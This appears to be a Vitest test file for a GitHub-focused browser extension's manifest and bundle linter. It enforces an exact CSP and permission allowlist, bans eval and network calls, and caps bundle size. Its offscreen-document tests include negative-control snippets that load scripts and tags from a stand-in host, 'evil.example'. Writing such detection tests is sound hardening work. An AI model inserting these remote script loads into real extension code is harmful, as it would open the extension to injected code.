import { describe, expect, it } from "vitest";
import { EXPECTED_CONTENT_SECURITY_POLICY } from "./extensionPagesCsp.ts";
import { LAZY_CHUNK_WAR_RESOURCE, lintManifest, lintOffscreen, lintOffscreenDocument } from "./manifest-lint.ts";
import { BUDGET_GZ_BYTES, evaluateSize, LAZY_CHUNK_FILE } from "./size-gate.ts";

const GOOD_BUNDLE =
  'const o={noScriptStartedPostMessage:!0};this.options?.noScriptStartedPostMessage||window.postMessage("x","*");';
const good = {
  manifest_version: 3,
  permissions: ["offscreen"],
  host_permissions: ["https://codeload.github.com/*"],
  content_security_policy: EXPECTED_CONTENT_SECURITY_POLICY,
  content_scripts: [{ matches: ["https://github.com/*"], js: ["content-scripts/content.js"] }],
  web_accessible_resources: [{ resources: ["lazy.js"], matches: ["https://github.com/*"], use_dynamic_url: true }],
};
const cs = (extra: Record<string, unknown>) => ({
  ...good,
  content_scripts: [{ ...good.content_scripts[0], ...extra }],
});
const read = (src: string) => () => src;
const lint = (m: unknown, src = GOOD_BUNDLE) => lintManifest(m, read(src));

const GOOD_CSP =
  "default-src 'none'; script-src 'self'; object-src 'self'; connect-src https://codeload.github.com https://api.github.com";
const withCsp = (content_security_policy: unknown) => ({ ...good, content_security_policy });
const withPages = (extension_pages: unknown) => withCsp({ extension_pages });

describe("lintManifest content_security_policy (CIB-29 E2: exact equality, no variants)", () => {
  it("pins the literal founder-directed string (the constant cannot drift silently)", () => {
    expect(EXPECTED_CONTENT_SECURITY_POLICY).toEqual({ extension_pages: GOOD_CSP });
    expect(lint(withPages(GOOD_CSP))).toEqual([]);
  });
  it.each([
    ["absent", { ...good, content_security_policy: undefined }],
    ["null", withCsp(null)],
    ["the old default (script-src only)", withPages("script-src 'self';")],
    [
      "the WXT/MV3 default with wasm-unsafe-eval",
      withPages("script-src 'self' 'wasm-unsafe-eval'; object-src 'self';"),
    ],
    ["a permissive policy", withPages("script-src *")],
    ["a string-form policy (MV2 shape)", withCsp(GOOD_CSP)],
    ["an empty extension_pages", withPages("")],
    ["a non-string extension_pages", withPages(["x"])],
    ["extension_pages absent", withCsp({})],
    ["connect-src missing", withPages("default-src 'none'; script-src 'self'; object-src 'self'")],
    ["connect-src empty (none)", withPages(`${GOOD_CSP.split("; connect-src")[0]}; connect-src 'none'`)],
    ["default-src missing", withPages(GOOD_CSP.replace("default-src 'none'; ", ""))],
    ["an extra host", withPages(`${GOOD_CSP} https://raw.githubusercontent.com`)],
    ["an extra https wildcard", withPages(`${GOOD_CSP} https:`)],
    ["a wildcard host in place of the allowlist", withPages(GOOD_CSP.replace("https://api.github.com", "https://*"))],
    ["a localhost host", withPages(`${GOOD_CSP} http://127.0.0.1`)],
    ["the api host dropped", withPages(GOOD_CSP.replace(" https://api.github.com", ""))],
    ["the codeload host dropped", withPages(GOOD_CSP.replace(" https://codeload.github.com", ""))],
    [
      "wasm-unsafe-eval added",
      withPages(GOOD_CSP.replace("script-src 'self'", "script-src 'self' 'wasm-unsafe-eval'")),
    ],
    ["unsafe-eval added", withPages(GOOD_CSP.replace("script-src 'self'", "script-src 'self' 'unsafe-eval'"))],
    ["unsafe-inline added", withPages(GOOD_CSP.replace("script-src 'self'", "script-src 'self' 'unsafe-inline'"))],
    ["self added to connect-src", withPages(`${GOOD_CSP} 'self'`)],
    ["a worker-src directive added", withPages(`${GOOD_CSP}; worker-src 'self'`)],
    ["a doubled space", withPages(GOOD_CSP.replace("script-src 'self'", "script-src  'self'"))],
    ["a trailing semicolon", withPages(`${GOOD_CSP};`)],
    ["a trailing space", withPages(`${GOOD_CSP} `)],
    ["a leading space", withPages(` ${GOOD_CSP}`)],
    ["a trailing newline", withPages(`${GOOD_CSP}\n`)],
    [
      "directives reordered",
      withPages(
        `connect-src https://codeload.github.com https://api.github.com; ${GOOD_CSP.split("; connect-src")[0]}`,
      ),
    ],
    [
      "hosts swapped",
      withPages(
        GOOD_CSP.replace(
          "https://codeload.github.com https://api.github.com",
          "https://api.github.com https://codeload.github.com",
        ),
      ),
    ],
    ["upper-cased", withPages(GOOD_CSP.toUpperCase())],
    ["a path on a host", withPages(GOOD_CSP.replace("https://api.github.com", "https://api.github.com/"))],
    [
      "a CSP-level sandbox key",
      withCsp({ extension_pages: GOOD_CSP, sandbox: "sandbox allow-scripts; script-src 'self'" }),
    ],
    ["an unknown CSP-level key", withCsp({ extension_pages: GOOD_CSP, other: "x" })],
    ["a top-level sandbox key beside the right CSP", { ...withPages(GOOD_CSP), sandbox: { pages: ["a.html"] } }],
  ])("rejects %s", (_name, m) => {
    expect(lint(m).join("\n")).toContain("content_security_policy must be exactly");
  });
  it("names a top-level sandbox key as its own error as well", () => {
    expect(lint({ ...withPages(GOOD_CSP), sandbox: { pages: ["a.html"] } }).join("\n")).toContain('key "sandbox"');
  });
});

describe("lintManifest", () => {
  it("accepts the expected manifest and bundle", () => {
    expect(lint(good)).toEqual([]);
  });
  it.each([
    ["permissions (extra tabs)", { ...good, permissions: ["offscreen", "tabs"] }, "permissions must be exactly"],
    [
      "permissions (extra scripting)",
      { ...good, permissions: ["offscreen", "scripting"] },
      "permissions must be exactly",
    ],
    ["permissions (extra storage)", { ...good, permissions: ["offscreen", "storage"] }, "permissions must be exactly"],
    ["permissions (offscreen missing)", { ...good, permissions: [] }, "permissions must be exactly"],
    ["permissions (absent)", { ...good, permissions: undefined }, "permissions must be exactly"],
    ["permissions (not an array)", { ...good, permissions: "offscreen" }, "permissions must be exactly"],
    ["host_permissions (wildcard)", { ...good, host_permissions: ["https://*/*"] }, "host_permissions must be exactly"],
    [
      "host_permissions (<all_urls>)",
      { ...good, host_permissions: ["<all_urls>"] },
      "host_permissions must be exactly",
    ],
    [
      "host_permissions (http)",
      { ...good, host_permissions: ["http://codeload.github.com/*"] },
      "host_permissions must be exactly",
    ],
    [
      "host_permissions (api.github.com)",
      { ...good, host_permissions: ["https://codeload.github.com/*", "https://api.github.com/*"] },
      "host_permissions must be exactly",
    ],
    [
      "host_permissions (other github subdomain)",
      { ...good, host_permissions: ["https://raw.github.com/*"] },
      "host_permissions must be exactly",
    ],
    [
      "host_permissions (github wildcard subdomain)",
      { ...good, host_permissions: ["https://*.github.com/*"] },
      "host_permissions must be exactly",
    ],
    ["host_permissions (empty)", { ...good, host_permissions: [] }, "host_permissions must be exactly"],
    ["host_permissions (absent)", { ...good, host_permissions: undefined }, "host_permissions must be exactly"],
    ["optional_host_permissions", { ...good, optional_host_permissions: ["https://*/*"] }, "optional_host_permissions"],
    ["web_accessible_resources", { ...good, web_accessible_resources: [] }, "web_accessible_resources"],
    [
      "web_accessible_resources (non-empty)",
      { ...good, web_accessible_resources: [{ resources: ["offscreen.html"], matches: ["https://github.com/*"] }] },
      "web_accessible_resources",
    ],
    ["externally_connectable", { ...good, externally_connectable: { matches: [] } }, "externally_connectable"],
    ["manifest_version", { ...good, manifest_version: 2 }, "manifest_version must be 3"],
    [
      "content_scripts matches",
      { ...good, content_scripts: [{ matches: ["<all_urls>"], js: ["a.js"] }] },
      "content_scripts must be one entry",
    ],
    ["content_scripts count (none)", { ...good, content_scripts: [] }, "content_scripts must be one entry"],
    [
      "content_scripts count (two)",
      { ...good, content_scripts: [good.content_scripts[0], good.content_scripts[0]] },
      "content_scripts must be one entry",
    ],
  ])("rejects a bad %s", (_name, m, fragment) => {
    expect(lint(m).join("\n")).toContain(fragment);
  });
  it.each([
    ["optional_permissions (non-empty)", { ...good, optional_permissions: ["tabs"] }, "optional_permissions"],
    ["optional_permissions (empty)", { ...good, optional_permissions: [] }, "optional_permissions"],
    [
      "declarative_net_request",
      { ...good, declarative_net_request: { rule_resources: [] } },
      'key "declarative_net_request"',
    ],
    ["sandbox", { ...good, sandbox: { pages: ["a.html"] } }, 'key "sandbox"'],
    ["side_panel", { ...good, side_panel: { default_path: "a.html" } }, 'key "side_panel"'],
    ["commands", { ...good, commands: {} }, 'key "commands"'],
    ["action", { ...good, action: {} }, 'key "action"'],
    ["chrome_url_overrides", { ...good, chrome_url_overrides: { newtab: "a.html" } }, 'key "chrome_url_overrides"'],
    ["content_scripts world", cs({ world: "MAIN" }), "content_scripts[0].world"],
    ["content_scripts all_frames", cs({ all_frames: true }), "content_scripts[0].all_frames"],
    [
      "content_scripts exclude_matches",
      cs({ exclude_matches: ["https://github.com/a"] }),
      "content_scripts[0].exclude_matches",
    ],
    ["content_scripts match_origin_as_fallback", cs({ match_origin_as_fallback: true }), "match_origin_as_fallback"],
    ["content_scripts run_at document_start", cs({ run_at: "document_start" }), "run_at must be document_idle"],
  ])("rejects an unlisted manifest surface: %s", (_name, m, fragment) => {
    expect(lint(m).join("\n")).toContain(fragment);
  });
  it("accepts run_at document_idle and a version/name/description/background manifest", () => {
    expect(lint(cs({ run_at: "document_idle" }))).toEqual([]);
    expect(lint({ ...good, name: "n", description: "d", version: "1.0.0" })).toEqual([]);
  });
  it("accepts exactly the founder-approved permissions (offscreen, codeload.github.com) and nothing else", () => {
    expect(lint(good)).toEqual([]);
    expect(good.permissions).toEqual(["offscreen"]);
    expect(good.host_permissions).toEqual(["https://codeload.github.com/*"]);
  });
  it.each([
    ["XMLHttpRequest", "new XMLHttpRequest()"],
    ["WebSocket", "new WebSocket('x')"],
    ["sendBeacon", "navigator.sendBeacon('x')"],
  ])("rejects %s in the bundle", (_name, snippet) => {
    expect(lint(good, `${GOOD_BUNDLE}${snippet}`).join()).toContain("network");
  });
  it("rejects a gated postMessage when the opt-out is missing, and an opt-out with an extra ungated call", () => {
    expect(lint(good, 'this.options?.noScriptStartedPostMessage||window.postMessage("x","*");').join()).toContain(
      "optedOut=false",
    );
    expect(lint(good, `${GOOD_BUNDLE}window.postMessage(1,"*");`).join()).toContain("found 2");
  });
  it.each([
    ["content_scripts not an array", { ...good, content_scripts: "x" }],
    ["entry not an object", { ...good, content_scripts: [null] }],
    ["js not an array", { ...good, content_scripts: [{ matches: ["https://github.com/*"], js: "a.js" }] }],
    ["js entry not a string", { ...good, content_scripts: [{ matches: ["https://github.com/*"], js: ["a.js", 5] }] }],
    [
      "css not an array",
      { ...good, content_scripts: [{ matches: ["https://github.com/*"], js: ["a.js"], css: "x.css" }] },
    ],
  ])("fails closed on a malformed shape: %s", (_name, m) => {
    expect(lint(m).length).toBeGreaterThan(0);
    expect(evaluateSize(m, () => 1).ok).toBe(false);
  });
  it("rejects a bundle without the postMessage opt-out (negative control)", () => {
    const errs = lint(
      good,
      'this.options?.noScriptStartedPostMessage||window.postMessage("x","*");noScriptStartedPostMessage:!1',
    );
    expect(errs.join()).toContain("optedOut=false");
  });
  it("rejects an extra, ungated postMessage", () => {
    expect(lint(good, `${GOOD_BUNDLE}window.postMessage(1,"*");`).join()).toContain("postMessage must be opted out");
  });
  it("rejects eval, new Function and network calls in the bundle", () => {
    expect(lint(good, `${GOOD_BUNDLE}eval("1")`).join()).toContain("eval");
    expect(lint(good, `${GOOD_BUNDLE}new Function("1")`).join()).toContain("eval");
    expect(lint(good, `${GOOD_BUNDLE}fetch("x")`).join()).toContain("network");
  });
  it("rejects node: modules and tooling paths in the bundle (CIB-40)", () => {
    expect(lint(good, `${GOOD_BUNDLE}import x from "node:fs"`).join()).toContain("node: module");
    expect(lint(good, `${GOOD_BUNDLE}var p="tools/bench/x"`).join()).toContain("tooling paths");
  });
  it("rejects TypeScript compiler residue in the content script bundle (ADR-0006)", () => {
    expect(lint(good, `${GOOD_BUNDLE}var k=ts.SyntaxKind;`).join()).toContain("TypeScript compiler residue");
  });
  it("lints the background service worker bundle too", () => {
    const withWorker = { ...good, background: { service_worker: "background.js" } };
    const lintWorker = (src: string) =>
      lintManifest(withWorker, (rel) => (rel === "background.js" ? src : GOOD_BUNDLE));
    expect(lintWorker("fetch('x');var a=1;")).toEqual([]);
    expect(lintWorker('import ts from "typescript";').join()).toContain("background.js: bundle contains TypeScript");
    expect(lintWorker('import x from "node:fs"').join()).toContain("background.js: bundle references a node: module");
    expect(lintWorker("eval('1')").join()).toContain("background.js must not use eval");
    const unreadable = lintManifest(withWorker, (rel) => {
      if (rel === "background.js") throw new Error("ENOENT");
      return GOOD_BUNDLE;
    });
    expect(unreadable.join()).toContain("cannot read declared service worker");
  });
  it("reports an unreadable declared bundle instead of passing", () => {
    const errs = lintManifest(good, () => {
      throw new Error("ENOENT");
    });
    expect(errs.join()).toContain("cannot read declared content script");
  });
  it("does not crash on a non-object manifest", () => {
    expect(lintManifest(null, read(""))).toEqual(["manifest is not an object"]);
  });
});

describe("evaluateSize", () => {
  it("passes under budget and reports sizes", () => {
    const r = evaluateSize(good, () => 1500);
    expect(r).toMatchObject({ ok: true, totalGz: 1500 });
  });
  it("fails over budget and passes exactly at budget", () => {
    expect(evaluateSize(good, () => BUDGET_GZ_BYTES + 1).ok).toBe(false);
    expect(evaluateSize(good, () => BUDGET_GZ_BYTES).ok).toBe(true);
  });
  it("fails closed when no content script is declared", () => {
    expect(evaluateSize({ manifest_version: 3 }, () => 1).ok).toBe(false);
  });
  it("fails when a declared file is missing", () => {
    expect(evaluateSize(good, () => null).errors.join()).toContain("missing");
  });
  it("sums css as well as js", () => {
    const m = { content_scripts: [{ matches: [], js: ["a.js"], css: ["a.css"] }] };
    expect(evaluateSize(m, () => 100).totalGz).toBe(200);
  });
});

describe("lintOffscreen (network ban)", () => {
  const html = '<!doctype html><script type="module" src="/chunks/offscreen-abc.js"></script>';
  const lintDoc = (js: string, doc = html) => lintOffscreenDocument(doc, () => js);
  it("accepts an inert document and bundle", () => {
    expect(lintDoc("var a=1;")).toEqual([]);
    expect(lintOffscreen("export{};")).toEqual([]);
  });
  it.each([
    ["fetch", "fetch('https://codeload.github.com/x')"],
    ["globalThis.fetch", "globalThis.fetch(u)"],
    ["XMLHttpRequest", "new XMLHttpRequest()"],
    ["WebSocket", "new WebSocket('wss://x')"],
    ["EventSource", "new EventSource('/e')"],
    ["sendBeacon", "navigator.sendBeacon('x')"],
    ["importScripts remote", "importScripts('https://evil.example/a.js')"],
    ["importScripts protocol-relative", "importScripts('//evil.example/a.js')"],
    ["importScripts non-literal", "importScripts(u)"],
    ["import() remote", "import('https://evil.example/a.js')"],
    ["eval", "eval('1')"],
  ])("rejects %s in the offscreen bundle (negative control)", (_n, snippet) => {
    expect(lintDoc(`var a=1;${snippet}`).length).toBeGreaterThan(0);
  });
  it("allows importScripts of a local literal file", () => {
    expect(lintOffscreen("importScripts('analyzer-worker.js')")).toEqual([]);
  });
  it("rejects node: and typescript-free residue rules like other bundles", () => {
    expect(lintDoc('import x from "node:fs"').join()).toContain("node: module");
  });
  it.each([
    ["Worker", "new Worker('w.js')"],
    ["SharedWorker", "new SharedWorker('w.js')"],
    ["WebAssembly", "WebAssembly.instantiate(b)"],
    ["non-literal import()", "import(u)"],
    ["Function constructor", "Function('return 1')()"],
    ["aliased eval", "const e=eval;e('1')"],
  ])("rejects %s in the offscreen bundle (negative control)", (_n, snippet) => {
    expect(lintOffscreen(`var a=1;${snippet}`).length).toBeGreaterThan(0);
  });
  it("accepts import.meta and a literal local import()", () => {
    expect(lintOffscreen("var u=import.meta.url;import('./a.js')")).toEqual([]);
  });
  it.each([
    ["link", '<link rel="stylesheet" href="https://evil.example/a.css">'],
    ["img", '<img src="https://evil.example/a.png">'],
    ["iframe", '<iframe src="https://evil.example"></iframe>'],
    ["form", '<form action="https://evil.example"></form>'],
    ["base", '<base href="https://evil.example/">'],
    ["object", '<object data="https://evil.example"></object>'],
    ["embed", '<embed src="https://evil.example">'],
    ["svg use", '<svg><use href="https://evil.example/a.svg#x"></use></svg>'],
    ["meta refresh", '<meta http-equiv="refresh" content="0;url=https://evil.example">'],
  ])("rejects <%s> in the offscreen document", (_n, tag) => {
    expect(
      lintDoc("var a=1;", `<html><head>${tag}</head><body><script type="module" src="/a.js"></script></body></html>`)
        .length,
    ).toBeGreaterThan(0);
  });
  it("accepts the minimal built document and rejects two scripts", () => {
    const ok =
      '<!doctype html><html lang="en"><head><meta charset="utf-8" /><title>t</title></head><body><script type="module" crossorigin src="/chunks/o.js"></script></body></html>';
    expect(lintDoc("var a=1;", ok)).toEqual([]);
    expect(lintDoc("var a=1;", ok.replace("</body>", '<script src="/b.js"></script></body>')).join()).toContain(
      "exactly one script",
    );
  });
  it("rejects an inline script, a remote script, a missing script and an unreadable one", () => {
    expect(lintDoc("", "<script>1</script>").join()).toContain("inline script");
    expect(lintDoc("", '<script src="https://evil.example/a.js"></script>').join()).toContain("remote script");
    expect(lintDoc("", "<html></html>").join()).toContain("exactly one script");
    const unreadable = lintOffscreenDocument(html, () => {
      throw new Error("ENOENT");
    });
    expect(unreadable.join()).toContain("cannot read offscreen script");
  });
});

describe("lintManifest web_accessible_resources allowlist (ADR-0009)", () => {
  const war = { resources: ["lazy.js"], matches: ["https://github.com/*"], use_dynamic_url: true };
  const withWar = (w: unknown) => ({ ...good, web_accessible_resources: w });

  it("keeps the allowlisted resource in sync with the built chunk file", () => {
    expect(LAZY_CHUNK_WAR_RESOURCE).toBe(LAZY_CHUNK_FILE);
  });
  it("accepts the exact allowed entry", () => {
    expect(lint(withWar([war]))).toEqual([]);
    expect(lint(good)).toEqual([]);
  });
  it("requires the entry: an absent WAR fails (the ADR-0009 flip)", () => {
    expect(lint(withWar(undefined))).toEqual([
      "web_accessible_resources is required: exactly the allowlisted lazy chunk entry (ADR-0009)",
    ]);
  });
  const SHAPE = "web_accessible_resources must be exactly one allowlisted entry (ADR-0009)";
  const RES = 'web_accessible_resources resources must be exactly ["lazy.js"]';
  const MATCH = 'web_accessible_resources matches must be exactly ["https://github.com/*"]';
  const DYN = "web_accessible_resources use_dynamic_url must be true";
  const KEY = (k: string) => `web_accessible_resources entry key "${k}" is not allowed`;
  it.each([
    ["empty array", [], [SHAPE]],
    ["null entry", [null], ["web_accessible_resources entry must be an object (ADR-0009)"]],
    ["extra resource", [{ ...war, resources: ["lazy.js", "background.js"] }], [RES]],
    ["other resource", [{ ...war, resources: ["offscreen.html"] }], [RES]],
    ["wildcard resource", [{ ...war, resources: ["*"] }], [RES]],
    ["glob resource", [{ ...war, resources: ["*.js"] }], [RES]],
    ["extra match origin", [{ ...war, matches: ["https://github.com/*", "https://gist.github.com/*"] }], [MATCH]],
    ["wildcard subdomain match", [{ ...war, matches: ["https://*.github.com/*"] }], [MATCH]],
    ["<all_urls> match", [{ ...war, matches: ["<all_urls>"] }], [MATCH]],
    ["missing use_dynamic_url", [{ resources: war.resources, matches: war.matches }], [DYN]],
    ["use_dynamic_url false", [{ ...war, use_dynamic_url: false }], [DYN]],
    ["use_dynamic_url truthy string", [{ ...war, use_dynamic_url: "true" }], [DYN]],
    ["extension_ids wildcard", [{ ...war, extension_ids: ["*"] }], [KEY("extension_ids")]],
    ["extension_ids list", [{ ...war, extension_ids: ["abcdefghijklmnopabcdefghijklmnop"] }], [KEY("extension_ids")]],
    ["second entry", [war, { resources: ["x.js"], matches: ["https://github.com/*"], use_dynamic_url: true }], [SHAPE]],
    ["string (MV2) entry", ["lazy.js"], ["web_accessible_resources entry must be an object (ADR-0009)"]],
    ["not an array", war, [SHAPE]],
  ])("rejects %s with the specific error", (_name, w, expected) => {
    expect(lint(withWar(w))).toEqual(expected);
  });
  it("still rejects the scripting permission alongside an allowed WAR", () => {
    const errors = lint({ ...withWar([war]), permissions: ["offscreen", "scripting"] });
    expect(errors.join("\n")).toContain("permissions must be exactly");
  });
  it("still rejects an extra content-script match origin alongside an allowed WAR", () => {
    const m = { ...withWar([war]), content_scripts: [{ ...good.content_scripts[0], matches: ["<all_urls>"] }] };
    expect(lint(m).join("\n")).toContain("content_scripts must be one entry matching exactly");
  });
});
